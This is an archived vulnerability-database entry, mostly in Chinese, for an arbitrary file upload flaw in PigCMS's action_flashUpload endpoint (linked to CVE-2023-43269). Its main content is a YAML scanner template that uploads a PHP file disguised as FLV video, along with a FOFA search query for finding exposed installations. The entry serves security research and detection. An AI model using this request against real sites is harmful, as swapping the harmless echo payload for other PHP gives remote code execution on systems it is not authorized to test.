---
title: 'pigcms-file-upload: PigCMS File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PigCMS File Upload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/pigcms-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/ZZ8bRJ4-87lu49fGPtuNEuwbOc8yZlsTPrtdV8kYiaWXdngz9v_iH2vAmHkW9TDM1zX4X1MT6iaS
references:
- https://www.cvedetails.com/cve/CVE-2023-43269/
- https://github.com/xhs-d/PigCMS
- https://github.com/thatformat/Hvv2023/blob/main/PigCMS%20action_flashUpload%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.txt
- https://cve.imfht.com/detail/CVE-2023-43269
- https://peiqi.wgpsec.org/wiki/cms/PigCMS/PigCMS%20action_flashUpload%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/43
- https://github.com/a3147972/pigcms
---

# pigcms-file-upload: PigCMS File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZZ8bRJ4-87lu49fGPtuNEuwbOc8yZlsTPrtdV8kYiaWXdngz9v_iH2vAmHkW9TDM1zX4X1MT6iaS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PigCMS File Upload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="PigCms客户管理系统"

## PoC

```yaml
id: pigcms-file-upload

info:
  name: PigCMS File Upload
  author: xpoc
  severity: critical
  verified: false
  description: |-
    fofa: app="PigCms客户管理系统"
  reference:
    - https://xz.aliyun.com/t/10470
  tags: pigcms,upload
  created: 2023/06/22

set:
  r1: randomLowercase(8)
  r2: randomLowercase(8)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /cms/manage/admin.php?m=manage&c=background&a=action_flashUpload
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n
        Content-Disposition: form-data; name=\"filePath\"; filename=\"{{r1}}.php\"\r\n
        Content-Type: video/x-flv\r\n
        \r\n
        <?php echo \"{{r2}}\"; unlink(__FILE__); ?>\r\n
        ------WebKitFormBoundary{{rboundary}}--\r\n
        "
    expression: response.status == 302 && response.body.bcontains(b"MAIN_URL_ROOT/")
    #     output:
    #         search: '"MAIN_URL_ROOT(?P<path>.+)".bsubmatch(response.body)'
    #         path: search["path"]
    # r1:
    #     request:
    #         method: GET
    #         path: /cms/{{path}}
    #     expression: response.status == 200 && response.body.bcontains(bytes(r2))
expression: r0() # && r1()
```

独立文件：[`pocs/2025/2025_pigcms-file-upload-pigcms-file-upload.yaml`](../../pocs/2025/2025_pigcms-file-upload-pigcms-file-upload.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/pigcms-file-upload.yaml
- https://www.cvedetails.com/cve/CVE-2023-43269/
- https://github.com/xhs-d/PigCMS
- https://github.com/thatformat/Hvv2023/blob/main/PigCMS%20action_flashUpload%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.txt
- https://cve.imfht.com/detail/CVE-2023-43269
- https://peiqi.wgpsec.org/wiki/cms/PigCMS/PigCMS%20action_flashUpload%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/43
- https://github.com/a3147972/pigcms
